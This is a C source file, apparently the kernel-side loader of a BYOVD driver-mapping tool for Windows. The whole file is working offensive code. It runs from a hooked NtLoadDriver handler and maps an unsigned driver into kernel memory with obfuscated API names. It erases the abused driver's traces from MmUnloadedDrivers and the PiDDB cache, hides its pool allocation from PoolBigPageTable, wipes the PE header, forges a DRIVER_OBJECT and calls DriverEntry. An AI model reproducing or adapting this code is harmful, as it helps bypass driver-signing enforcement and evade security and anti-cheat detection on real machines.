// loader.c - kernel side blob. copied into nt padding and jumped to from the
// hooked NtLoadDriver handler. maps the .sys, wipes traces, calls DriverEntry.
// freestanding: no crt, no globals, no string literals (compiler puts those in
// .rdata and this only copies .text into the cave).

#include "loader_abi.h"

#pragma function(memcpy, memset, memcmp)

// volatile stops msvc from turning these into calls to themselfs
void* memcpy(void* d, const void* s, size_t n) {
    volatile uint8_t* dd = (volatile uint8_t*)d;
    const volatile uint8_t* ss = (const volatile uint8_t*)s;
    for (size_t i = 0; i < n; i++) dd[i] = ss[i];
    return d;
}
void* memset(void* d, int v, size_t n) {
    volatile uint8_t* dd = (volatile uint8_t*)d;
    volatile uint8_t vv = (uint8_t)v;
    for (size_t i = 0; i < n; i++) dd[i] = vv;
    return d;
}
int memcmp(const void* a, const void* b, size_t n) {
    const volatile uint8_t* x = (const volatile uint8_t*)a;
    const volatile uint8_t* y = (const volatile uint8_t*)b;
    for (size_t i = 0; i < n; i++) if (x[i] != y[i]) return x[i] - y[i];
    return 0;
}
void __chkstk(void) {}

extern void do_stac(void);
extern void do_clac(void);

typedef uint8_t  u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;
typedef int32_t  s32;
typedef int64_t  s64;

#define KPTR_MIN 0xFFFF800000000000ULL
#define KPTR_MAX 0xFFFFFFFFFFFF0000ULL

static u16 rd16(u64 a) { return *(volatile u16*)a; }
static u32 rd32(u64 a) { return *(volatile u32*)a; }
static u64 rd64(u64 a) { return *(volatile u64*)a; }
static void wr64(u64 a, u64 v) { *(volatile u64*)a = v; }

static int is_kva(u64 p) { return p >= KPTR_MIN && p < KPTR_MAX; }

static char lc1(char c) {
    if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
    return c;
}
static char lc2(u16 c) {
    if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
    return (char)c;
}

static int strieq(const char* a, const char* b) {
    for (;; a++, b++) {
        char ca = lc1(*a), cb = lc1(*b);
        if (ca != cb) return 0;
        if (!ca) return 1;
    }
}

// wide (UTF-16) buffer vs NUL-terminated ASCII name, case-insensitive
static int wide_eq(const u16* w, u16 bytes, const char* a) {
    if (!w || (bytes & 1)) return 0;
    u32 n = (u32)(bytes / 2);
    for (u32 i = 0; i < n; i++) {
        char ac = a[i];
        if (!ac) return 0;
        if (lc2(w[i]) != lc1(ac)) return 0;
    }
    return a[n] == 0;
}

// case-insensitive suffix compare on UTF-16 strings
static int wendswith(const u16* hay, u16 hay_chars, const u16* needle, u16 needle_chars) {
    if (!hay || hay_chars < needle_chars) return 0;
    const u16* h = hay + (hay_chars - needle_chars);
    for (u16 i = 0; i < needle_chars; i++) {
        u16 x = h[i], y = needle[i];
        if (x >= 'A' && x <= 'Z') x += 32;
        if (y >= 'A' && y <= 'Z') y += 32;
        if (x != y) return 0;
    }
    return 1;
}

static int suffix_eq8(const u8* hay, u32 n, const u8* needle, u32 m) {
    if (!hay || n < m) return 0;
    const u8* h = hay + (n - m);
    for (u32 i = 0; i < m; i++) {
        u8 a = h[i], b = needle[i];
        if (a >= 'A' && a <= 'Z') a += 32;
        if (b >= 'A' && b <= 'Z') b += 32;
        if (a != b) return 0;
    }
    return 1;
}

// walk a module EAT by name
static u64 get_exp(u64 base, const char* name) {
    if (!is_kva(base)) return 0;
    u32 lfanew = rd32(base + 0x3C);
    if (lfanew == 0 || lfanew > 0x1000) return 0;
    u64 nt = base + lfanew;
    if (rd32(nt) != 0x00004550) return 0;
    u64 opt = nt + 0x18;
    if (rd16(opt) != 0x20B) return 0;
    u32 erva = rd32(opt + 0x70);
    u32 esz  = rd32(opt + 0x74);
    if (!erva || !esz) return 0;
    u64 exp = base + erva;
    u32 nnames = rd32(exp + 0x18);
    if (!nnames || nnames > 20000) return 0;
    u64 funcs = base + rd32(exp + 0x1C);
    u64 names = base + rd32(exp + 0x20);
    u64 ords  = base + rd32(exp + 0x24);
    for (u32 i = 0; i < nnames; i++) {
        u32 nrva = rd32(names + (u64)i * 4);
        if (!nrva) continue;
        const char* en = (const char*)(base + nrva);
        if (!strieq(en, name)) continue;
        u16 ordinal = rd16(ords + (u64)i * 2);
        u32 frva = rd32(funcs + (u64)ordinal * 4);
        if (!frva) return 0;
        if (frva >= erva && frva < erva + esz) return 0; // forwarded
        return base + frva;
    }
    return 0;
}

static u64 get_exp_ord(u64 base, u32 ordinal) {
    if (!is_kva(base)) return 0;
    u32 lfanew = rd32(base + 0x3C);
    if (lfanew == 0 || lfanew > 0x1000) return 0;
    u64 nt = base + lfanew;
    if (rd32(nt) != 0x00004550) return 0;
    u64 opt = nt + 0x18;
    if (rd16(opt) != 0x20B) return 0;
    u32 erva = rd32(opt + 0x70), esz = rd32(opt + 0x74);
    if (!erva || !esz) return 0;
    u64 exp = base + erva;
    u32 ebase = rd32(exp + 0x10);
    u32 nfuncs = rd32(exp + 0x14);
    if (ordinal < ebase || ordinal - ebase >= nfuncs) return 0;
    u64 funcs = base + rd32(exp + 0x1C);
    u32 frva = rd32(funcs + (u64)(ordinal - ebase) * 4);
    if (!frva || (frva >= erva && frva < erva + esz)) return 0;
    return base + frva;
}

static void mkstr(char* d, u64 q0, u64 q1, u64 q2, u64 q3) {
    u64* p = (u64*)d;
    p[0] = q0; p[1] = q1; p[2] = q2; p[3] = q3;
}

// find a loaded module by base name
static u64 find_module(u64 nt_base, const char* ascii_name) {
    char sym[32];
    mkstr(sym, 0x646564616F4C7350ULL, 0x694C656C75646F4DULL, 0x0000000000007473ULL, 0);
    u64 head = get_exp(nt_base, sym);
    if (!head || !is_kva(head)) return 0;
    u64 flink = rd64(head);
    for (u32 i = 0; i < 1024; i++) {
        if (!is_kva(flink) || flink == head) break;
        u64 entry = flink;
        u64 dll_base = rd64(entry + 0x30);
        u16 blen = rd16(entry + 0x58);
        u64 bbuf = rd64(entry + 0x60);
        if (dll_base && blen > 0 && blen <= 254 && is_kva(bbuf)) {
            if (wide_eq((const u16*)bbuf, blen, ascii_name)) return dll_base;
        }
        flink = rd64(entry);
    }
    return 0;
}

static void put_diag(u64* diag_slot, const char* s, u32 max) {
    u8* d = (u8*)diag_slot;
    for (u32 i = 0; i < max; i++) d[i] = 0;
    for (u32 i = 0; i < max && s[i]; i++) d[i] = (u8)s[i];
}



static u32 do_relocs(u64 dst, u64 opt, u64 image_size, u64* detail) {
    s64 delta = (s64)(dst - rd64(opt + 0x18));
    if (delta == 0) return 0;
    u32 rel_rva = rd32(opt + 0x70 + 5 * 8);
    u32 rel_sz  = rd32(opt + 0x70 + 5 * 8 + 4);
    if (!rel_rva || !rel_sz) return 0; // image has no absolute fixups
    if ((u64)rel_rva + rel_sz > image_size) { *detail = 0xE001; return 1; }
    u64 rel = dst + rel_rva;
    u32 consumed = 0;
    while (consumed + 8 <= rel_sz) {
        u32 page = rd32(rel + consumed);
        u32 blk  = rd32(rel + consumed + 4);
        if (!page && !blk) break;
        if (blk < 8 || (blk & 1) || blk > rel_sz - consumed) { *detail = 0xE002; return 1; }
        u32 count = (blk - 8) / 2;
        for (u32 i = 0; i < count; i++) {
            u16 ent = rd16(rel + consumed + 8 + (u64)i * 2);
            u16 type = (u16)(ent >> 12);
            u16 off  = (u16)(ent & 0xFFF);
            if (type == 10) {
                u64 slot = dst + page + off;
                if (slot + 8 > dst + image_size) { *detail = 0xE003; return 1; }
                *(volatile u64*)slot = *(volatile u64*)slot + (u64)delta;
            } else if (type != 0) {
                *detail = 0x100 + type;
                return 1;
            }
        }
        consumed += blk;
    }
    return 0;
}


static u32 fix_imports(u64 nt, u64 hal, u64 dst, u64 image_size, u64* diag) {
    u64 opt = dst + rd32(dst + 0x3C) + 0x18;
    u32 imp_rva = rd32(opt + 0x70 + 1 * 8);
    u32 imp_sz  = rd32(opt + 0x70 + 1 * 8 + 4);
    if (!imp_rva || !imp_sz) return 0;
    if ((u64)imp_rva + imp_sz > image_size) return LP_STATUS_BAD_PARAMS;

    char n_nt[32], n_nt2[32], n_hal[32];
    mkstr(n_nt, 0x6C6E726B736F746EULL, 0x000000006578652EULL, 0, 0);
    mkstr(n_nt2, 0x6C6E726B736F746EULL, 0, 0, 0);
    mkstr(n_hal, 0x006C6C642E6C6168ULL, 0, 0, 0);

    u64 desc = dst + imp_rva;
    for (u32 d = 0; d < 4096; d++, desc += 20) {
        if ((u64)(desc - dst) + 20 > image_size) return LP_STATUS_BAD_PARAMS;
        u32 name_rva = rd32(desc + 0x0C);
        u32 oft_rva  = rd32(desc + 0x00);
        u32 ft_rva   = rd32(desc + 0x10);
        if (!name_rva && !ft_rva) break;
        if (!name_rva || !ft_rva || (u64)name_rva >= image_size || (u64)ft_rva >= image_size)
            return LP_STATUS_BAD_PARAMS;
        const char* modname = (const char*)(dst + name_rva);
        u64 mbase = 0;
        if (strieq(modname, n_nt) || strieq(modname, n_nt2)) {
            mbase = nt;
        } else if (strieq(modname, n_hal)) {
            mbase = hal ? hal : find_module(nt, n_hal);
        } else {
            mbase = find_module(nt, modname);
        }
        const int mod_unknown = (mbase == 0);
        u64 lookup = dst + (oft_rva ? oft_rva : ft_rva);
        u64 iat    = dst + ft_rva;
        for (u32 t = 0; t < 8192; t++) {
            u64 tv = rd64(lookup + (u64)t * 8);
            if (!tv) break;
            u64 resolved = 0;
            if (tv & 0x8000000000000000ULL) {
                if (mbase) resolved = get_exp_ord(mbase, (u32)(tv & 0xFFFF));
                if (!resolved) {
                    put_diag(&diag[LP_DIAG_FAIL_MOD_LO], modname, 16);
                    return LP_STATUS_IMPORT_FUNC;
                }
            } else {
                u64 nrva = tv & 0x7FFFFFFFLL;
                if (nrva + 2 >= image_size) return LP_STATUS_BAD_PARAMS;
                const char* fname = (const char*)(dst + nrva + 2);
                if (mbase) resolved = get_exp(mbase, fname);
                if (!resolved) resolved = get_exp(nt, fname);
                if (!resolved) {
                    put_diag(&diag[LP_DIAG_FAIL_MOD_LO], modname, 16);
                    put_diag(&diag[LP_DIAG_FAIL_FN_LO], fname, 16);
                    return mod_unknown ? LP_STATUS_IMPORT_MODULE : LP_STATUS_IMPORT_FUNC;
                }
            }
            *(volatile u64*)(iat + (u64)t * 8) = resolved;
        }
    }
    return 0;
}


typedef struct _USTR {
    u16 Length;
    u16 MaximumLength;
    u16* Buffer;
} USTR;

static u64 clean_unloaded(u64 unloaded_va, const u8* name, u32 name_chars,
                          u64* valid_out, u64* match_out) {
    u64 arr = rd64(unloaded_va);
    if (!is_kva(arr)) return 0;
    u64 cleared = 0, valid = 0, matches = 0;
    for (u32 i = 0; i < 50; i++) {
        u64 e = arr + (u64)i * 0x28;
        u16 len = rd16(e);
        u64 buf = rd64(e + 8);
        if (!len || !buf) continue;
        if (!is_kva(buf) || len > 512) continue;
        valid++;
        // entry is an ANSI_STRING (len bytes @0, buffer @8), not unicode
        if (suffix_eq8((const u8*)buf, len, name, name_chars)) {
            matches++;
            u8* b = (u8*)buf;
            for (u16 j = 0; j < len; j++) b[j] = 0;
            memset((void*)e, 0, 0x28);
            cleared++;
        }
    }
    if (valid_out) *valid_out = valid;
    if (match_out) *match_out = matches;
    return cleared;
}

static u64 clean_piddb(u64 lock_va, u64 table_va, const u16* name, u16 name_chars,
                       u64 nt_base, u64 nt_size, u64* diag, u64* out_flags) {
    if (table_va < nt_base || table_va + 0x68 > nt_base + nt_size ||
        lock_va < nt_base || lock_va + 8 > nt_base + nt_size || nt_size < 0x1000) {
        *out_flags |= LP_SCRUB_PIDDB_SKIPPED;
        return 0;
    }
    u32 ng    = rd32(table_va + 0x2C);
    u32 depth = rd32(table_va + 0x30);
    u64 cmp   = rd64(table_va + 0x48);
    u64 alloc = rd64(table_va + 0x50);
    u64 fre   = rd64(table_va + 0x58);
    int pointers_ok = (cmp >= nt_base && cmp < nt_base + nt_size) &&
                      (alloc >= nt_base && alloc < nt_base + nt_size) &&
                      (fre >= nt_base && fre < nt_base + nt_size);
    if (ng > 0x10000 || depth > 0x40 || !pointers_ok) {
        *out_flags |= LP_SCRUB_PIDDB_SKIPPED;
        return 0;
    }
    diag[LP_DIAG_PIDDB_VALID] = 1;

    char n_acq[32], n_rel[32], n_del[32], n_enm[32];
    mkstr(n_acq, 0x7269757163417845ULL, 0x6372756F73655265ULL, 0x6973756C63784565ULL, 0x00006574694C6576ULL);
    mkstr(n_rel, 0x7361656C65527845ULL, 0x6372756F73655265ULL, 0x0000006574694C65ULL, 0);
    mkstr(n_del, 0x74656C65446C7452ULL, 0x746E656D656C4565ULL, 0x54636972656E6547ULL, 0x006C7641656C6261ULL);
    mkstr(n_enm, 0x656D756E456C7452ULL, 0x656E654765746172ULL, 0x656C626154636972ULL, 0x00000000006C7641ULL);
    u64 f_acq = get_exp(nt_base, n_acq);
    u64 f_rel = get_exp(nt_base, n_rel);
    u64 f_del = get_exp(nt_base, n_del);
    u64 f_enm = get_exp(nt_base, n_enm);
    if (!f_acq || !f_rel || !f_del || !f_enm) {
        *out_flags |= LP_SCRUB_PIDDB_SKIPPED;
        return 0;
    }

    typedef u8   (*acquire_t)(u64, u8);
    typedef void (*release_t)(u64);
    typedef u8   (*del_t)(u64, void*);
    typedef void* (*enum_t)(u64, u8);

    acquire_t acquire = (acquire_t)f_acq;
    release_t release = (release_t)f_rel;
    del_t     del     = (del_t)f_del;
    enum_t    enum_avl = (enum_t)f_enm;

    u64 total = 0, deleted = 0, found = 0, namelen = 0;
    acquire(lock_va, 1);
    u8 restart = 1;
    for (u32 guard = 0; guard < 0x20000; guard++) {
        void* e = enum_avl(table_va, restart);
        restart = 0;
        if (!e) break;
        total++;
        u64 eaddr = (u64)e;
        u16 len = rd16(eaddr + 0x10);
        u64 buf = rd64(eaddr + 0x18);
        if (!is_kva(buf) || !len || len > 512 || (len & 1)) continue;
        if (wendswith((const u16*)buf, (u16)(len / 2), name, name_chars)) {
            found++;
            namelen = len;
            u8 keybuf[0x38];
            memcpy(keybuf, (const void*)eaddr, 0x38);
            u64 flink = *(u64*)(keybuf);
            u64 blink = *(u64*)(keybuf + 8);
            if (is_kva(flink) && is_kva(blink)) {
                wr64(blink, flink);
                wr64(flink + 8, blink);
                *(u64*)(keybuf) = 0;
                *(u64*)(keybuf + 8) = 0;
            }
            if (del(table_va, keybuf)) deleted++;
            break;
        }
    }
    release(lock_va);
    diag[LP_DIAG_PIDDB_TOTAL] = total;
    diag[LP_DIAG_PIDDB_FLAGS] = found | (deleted << 1) | (namelen << 8);
    if (deleted) *out_flags |= LP_SCRUB_PIDDB_DELETED;
    return deleted;
}


typedef struct _DPC_CTX {
    u64 unloaded_va;
    u8 name[24];
} DPC_CTX;

#define TAIL_CTX    0x100
#define TAIL_TIMER  0x200
#define TAIL_DPC    0x240
#define TAIL_CODE   0x300

// Remove our entry from PoolBigPageTable (0x18-byte _POOL_TRACKER_BIG_PAGES:
// Va @ 0, tag @ 8, size @ 0x10). The table is a power-of-two linear-probe hash;
// marking Va | 1 is how ExRemovePoolTag frees a slot.
static u32 hide_bigpool(u64 nt_base, u64 nt_size, u64 glob_va, u64 size_va,
                           u64 alloc_base, u64 alloc_total) {
    if (!alloc_base || !alloc_total) return 0;
    if (glob_va < nt_base || glob_va + 8 > nt_base + nt_size) return 0x10;
    u64 tbl = rd64(glob_va);
    if (!is_kva(tbl)) return 0x10;
    u64 tsz = 0;
    if (size_va >= nt_base && size_va + 8 <= nt_base + nt_size) tsz = rd64(size_va);
    if (tsz < 16 || (tsz & (tsz - 1)) != 0 || tsz > 0x4000000ULL) return 0x11;

    char n_miv[32];
    mkstr(n_miv, 0x7264644173496D4DULL, 0x64696C6156737365ULL, 0, 0);
    u64 f_miv = get_exp(nt_base, n_miv);
    typedef u8 (*miv_t)(u64);
    miv_t miv = (miv_t)f_miv;

    u64 h = (u64)(u32)(alloc_base >> 12) * 0x9e5fULL;
    u64 start = (u32)((h ^ (h >> 32)) & (tsz - 1));
    for (u64 probe = 0; probe < tsz; probe++) {
        u64 i = (start + probe) & (tsz - 1);
        u64 e = tbl + i * 0x18ULL;
        if (miv && !miv(e)) return 0x12;
        if (rd64(e) != alloc_base) continue;
        if (miv && !miv(e + 16)) return 2;
        u32 key = rd32(e + 8);
        u64 nbytes = rd64(e + 0x10);
        if (key != (u32)LOADER_POOL_TAG || nbytes != alloc_total) return 2;
        // mark slot deleted the same way ExRemovePoolTag does: Va | 1
        wr64(e, alloc_base | 1ULL);
        return 1;
    }
    return 0;
}

__declspec(dllexport) u32 stage_entry(LOADER_PARAMS* p) {
    do_stac();

    u64 ret = LP_STATUS_OK;
    u64 driver_status = 0;
    u64 scrub_flags = 0;
    u64 alloc_base = 0;
    u64 total_alloc = 0;
    u64 alloc_size_out = 0;
    u64 diag_local[12];
    for (int i = 0; i < 12; i++) diag_local[i] = 0;

    if (!p || p->magic != LOADER_ABI_MAGIC) { ret = LP_STATUS_BAD_PARAMS; goto finish_no_write; }

    u64 user_image = p->user_image;
    u64 image_size = p->image_size;
    u64 nt_base    = p->nt_base;
    u64 hal_base   = p->hal_base;
    u64 entry_rva  = p->entry_rva;
    u64 lock_va    = p->piddb_lock_va;
    u64 table_va   = p->piddb_table_va;
    u64 unloaded_va = p->unloaded_va;
    u64 nt_size    = p->nt_image_size;
    u64 dpc_user   = p->dpc_blob_va;
    u64 dpc_size   = p->dpc_blob_size;
    u64 dpc_off    = p->dpc_entry_off;
    u64 poolbig_table_va = p->poolbig_table_va;
    u64 poolbig_size_va  = p->poolbig_size_va;

    if (!user_image || !nt_base || !image_size || image_size > 0x08000000ULL ||
        !entry_rva || entry_rva >= image_size || nt_size < 0x1000) {
        ret = LP_STATUS_BAD_PARAMS; goto finish;
    }

    // scrub existing BYOVD traces first so even a failed stage leaves nothing
    u16 suffix_w[12] = {'p','w','r','m','o','n','.','s','y','s',0};
    u8 suffix_a[16] = {'p','w','r','m','o','n','.','s','y','s',0};
    u16 suffix_chars = 10;

    if (unloaded_va >= nt_base && unloaded_va + 8 <= nt_base + nt_size) {
        u64 valid = 0, matches = 0;
        u64 cleared = clean_unloaded(unloaded_va, suffix_a, 10, &valid, &matches);
        diag_local[LP_DIAG_UNL_VALID] = valid;
        diag_local[LP_DIAG_UNL_MATCHES] = matches;
        diag_local[LP_DIAG_UNL_CLEARED] = cleared;
        if (cleared) scrub_flags |= LP_SCRUB_UNLOADED_CLEAR;
        if (!valid) scrub_flags |= LP_SCRUB_UNLOADED_SKIP;
    } else {
        scrub_flags |= LP_SCRUB_UNLOADED_SKIP;
    }

    if (lock_va && table_va && nt_size >= 0x1000) {
        clean_piddb(lock_va, table_va, suffix_w, suffix_chars, nt_base, nt_size,
                    diag_local, &scrub_flags);
    } else {
        scrub_flags |= LP_SCRUB_PIDDB_SKIPPED;
    }

    // alloc image + 0x2000 tail for DPC ctx/timer/dpc/code
    u64 aligned_img = (image_size + 0xFFFULL) & ~0xFFFULL;
    total_alloc = aligned_img + 0x2000ULL;
    char n_alloc[32];
    mkstr(n_alloc, 0x61636F6C6C417845ULL, 0x69576C6F6F506574ULL, 0x0000006761546874ULL, 0);
    u64 f_alloc = get_exp(nt_base, n_alloc);
    if (!f_alloc) { ret = LP_STATUS_ALLOC_FAILED; diag_local[LP_DIAG_EXTRA] = 0xE100; goto finish; }
    typedef u64 (*alloc_t)(u32, u64, u32);
    alloc_base = ((alloc_t)f_alloc)(0 /*NonPagedPool*/, total_alloc, (u32)LOADER_POOL_TAG);
    if (!is_kva(alloc_base)) { ret = LP_STATUS_ALLOC_FAILED; alloc_base = 0; goto finish; }
    alloc_size_out = total_alloc;

    // copy flat staged image
    memcpy((void*)alloc_base, (const void*)user_image, (size_t)image_size);

    if (rd16(alloc_base) != 0x5A4D) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE200; goto finish; }
    u64 lfanew = rd32(alloc_base + 0x3C);
    if (lfanew > 0x1000) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE201; goto finish; }
    u64 nt = alloc_base + lfanew;
    if (rd32(nt) != 0x00004550) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE202; goto finish; }
    u64 opt = nt + 0x18;
    if (rd16(opt) != 0x20B) { ret = LP_STATUS_BAD_PARAMS; diag_local[LP_DIAG_EXTRA] = 0xE203; goto finish; }

    // stage DPC blob and arm it for 10s (fires after ThrottleStop is unloaded)
    u64 tail = alloc_base + aligned_img;
    memset((void*)(tail + TAIL_CTX), 0, 0x200);
    if (dpc_user && dpc_size >= 16 && dpc_size <= 0x1800 && dpc_off < dpc_size) {
        memcpy((void*)(tail + TAIL_CODE), (const void*)dpc_user, (size_t)dpc_size);
        scrub_flags |= LP_SCRUB_DPC_BLOB_COPY;
    }
    if ((scrub_flags & LP_SCRUB_DPC_BLOB_COPY) &&
        unloaded_va >= nt_base && unloaded_va + 8 <= nt_base + nt_size) {
        char n_it[32], n_id[32], n_st[32];
        mkstr(n_it, 0x616974696E49654BULL, 0x656D6954657A696CULL, 0x0000000000000072ULL, 0);
        mkstr(n_id, 0x616974696E49654BULL, 0x00637044657A696CULL, 0, 0);
        mkstr(n_st, 0x6D6954746553654BULL, 0x0000000000007265ULL, 0, 0);
        u64 f_it = get_exp(nt_base, n_it);
        u64 f_id = get_exp(nt_base, n_id);
        u64 f_st = get_exp(nt_base, n_st);
        if (f_it && f_id && f_st) {
            DPC_CTX* c = (DPC_CTX*)(tail + TAIL_CTX);
            c->unloaded_va = unloaded_va;
            for (u32 i = 0; i < 24; i++) c->name[i] = 0;
            for (u32 i = 0; i < 16; i++) c->name[i] = suffix_a[i];
            u64 timer = tail + TAIL_TIMER;
            u64 dpc   = tail + TAIL_DPC;
            u64 dpc_fn = tail + TAIL_CODE + dpc_off;
            typedef void (*init_timer_t)(u64);
            typedef void (*init_dpc_t)(u64, u64, u64);
            typedef u8   (*set_timer_t)(u64, s64, u64);
            ((init_timer_t)f_it)(timer);
            ((init_dpc_t)f_id)(dpc, dpc_fn, (u64)c);
            s64 due = -(s64)10 * 1000 * 10000; // 10s relative (100ns units)
            // KeSetTimer returns TRUE only if the timer was already queued;
            // returning FALSE still means the new timer was armed.
            ((set_timer_t)f_st)(timer, due, dpc);
            scrub_flags |= LP_SCRUB_DPC_ARMED;
        } else {
            scrub_flags |= LP_SCRUB_DPC_SKIPPED;
        }
    } else {
        scrub_flags |= LP_SCRUB_DPC_SKIPPED;
    }

    // relocations
    {
        u64 detail = 0;
        if (do_relocs(alloc_base, opt, image_size, &detail) != 0) {
            ret = LP_STATUS_RELOC_ERROR;
            diag_local[LP_DIAG_EXTRA] = detail;
            goto finish;
        }
    }

    // imports
    {
        u32 ir = fix_imports(nt_base, hal_base, alloc_base, image_size, diag_local);
        if (ir != LP_STATUS_OK) { ret = ir; goto finish; }
    }

    // erase PE header
    {
        u32 hdrsz = rd32(opt + 0x3C);
        if (!hdrsz || hdrsz > image_size) hdrsz = 0x1000;
        if (hdrsz > 0x2000) hdrsz = 0x2000;
        memset((void*)alloc_base, 0, hdrsz);
    }

    // fake DRIVER_OBJECT: real header/type index, empty name, no \Driver entry
    {
        typedef struct _USTR_OBJ { u16 Length; u16 MaximumLength; u32 pad; u16* Buffer; } USTR_OBJ;
        u64 fake_obj = 0;
        char n_iot[32], n_obr[32], n_obd[32];
        mkstr(n_iot, 0x7265766972446f49ULL, 0x79547463656a624fULL, 0x0000000000006570ULL, 0);
        mkstr(n_obr, 0x657265666552624fULL, 0x63656a624f65636eULL, 0x656d614e794274ULL, 0);
        mkstr(n_obd, 0x666572654466624fULL, 0x624f65636e657265ULL, 0x000000007463656aULL, 0);
        u64 f_obr = get_exp(nt_base, n_obr);
        u64 f_obd = get_exp(nt_base, n_obd);
        u64 iot_var = get_exp(nt_base, n_iot);
        if (f_obr && f_obd && iot_var && is_kva(iot_var)) {
            u64 obj_type = rd64(iot_var);
            u16 dname[13] = {'\\','D','r','i','v','e','r','\\','d','i','s','k',0};
            USTR_OBJ us;
            us.Length = 24; us.MaximumLength = 26; us.pad = 0; us.Buffer = dname;
            typedef s32 (*obref_t)(u64, u32, u64, u32, u64, u32, u64, u64*);
            u64 real_obj = 0;
            s32 st = ((obref_t)f_obr)((u64)&us, 0x40 /*OBJ_CASE_INSENSITIVE*/, 0, 0,
                                      obj_type, 0 /*KernelMode*/, 0, &real_obj);
            if (st >= 0 && is_kva(real_obj)) {
                u64 real_hdr = real_obj - 0x30;
                u8 rti = *(volatile u8*)(real_hdr + 0x18);
                if (rti) {
                    u64 fa = ((alloc_t)f_alloc)(0x200 /*NonPagedPoolNx*/, 0x250, (u32)LOADER_POOL_TAG);
                    if (is_kva(fa)) {
                        memset((void*)fa, 0, 0x250);
                        u64 hdr = fa + 0x20;
                        wr64(hdr + 0x00, 0x1000);
                        wr64(hdr + 0x08, 0);
                        wr64(hdr + 0x10, 0);
                        u8 ti = (u8)(rti ^ (u8)((real_hdr >> 8) & 0xFF) ^ (u8)((hdr >> 8) & 0xFF));
                        *(volatile u8*)(hdr + 0x18) = ti;
                        *(volatile u8*)(hdr + 0x1A) = 0x02; // InfoMask: NameInfo present
                        fake_obj = fa + 0x50;
                        *(volatile u16*)(fake_obj + 0x00) = 4;     // IO_TYPE_DRIVER
                        *(volatile u16*)(fake_obj + 0x02) = 0x150; // sizeof(DRIVER_OBJECT)
                        wr64(fake_obj + 0x18, alloc_base);
                        wr64(fake_obj + 0x20, image_size);
                        wr64(fake_obj + 0x58, alloc_base + entry_rva);
                    }
                }
                typedef void (*deref_t)(u64);
                ((deref_t)f_obd)(real_obj);
            }
        }
        if (fake_obj) {
            typedef u32 (*entry_t)(u64, u64);
            driver_status = (u64)((entry_t)(alloc_base + entry_rva))(fake_obj, 0);
            diag_local[LP_DIAG_ENTRY_METHOD] = 1;
        } else {
            char n_io[32];
            mkstr(n_io, 0x6574616572436F49ULL, 0x0000726576697244ULL, 0, 0);
            u64 f_io = get_exp(nt_base, n_io);
            if (f_io) {
                typedef u32 (*io_create_driver_t)(u64, u64);
                driver_status = (u64)((io_create_driver_t)f_io)(0, alloc_base + entry_rva);
                diag_local[LP_DIAG_ENTRY_METHOD] = 2;
            } else {
                typedef u32 (*entry_t)(u64, u64);
                driver_status = (u64)((entry_t)(alloc_base + entry_rva))(0, 0);
                diag_local[LP_DIAG_ENTRY_METHOD] = 3;
            }
        }
    }

finish:
    {
        u64 verify = 0;
        u64 bpool = 0;
        if (alloc_base && ret == LP_STATUS_OK) {
            u8 allz = 1;
            for (u32 i = 0; i < 16; i++) if (*(volatile u8*)(alloc_base + i)) allz = 0;
            if (allz) verify = LP_VERIFY_MAGIC;
            bpool = hide_bigpool(nt_base, nt_size, poolbig_table_va, poolbig_size_va,
                                    alloc_base, total_alloc);
        }
        p->verify_marker = verify;
        p->bigpool_status = bpool;
    }
    p->alloc_base = alloc_base;
    p->status = ret;
    p->driver_status = driver_status;
    p->scrub_status = scrub_flags;
    p->alloc_total = alloc_size_out;
    for (int i = 0; i < 12; i++) p->diag[i] = diag_local[i];

finish_no_write:
    do_clac();
    return (u32)ret;
}
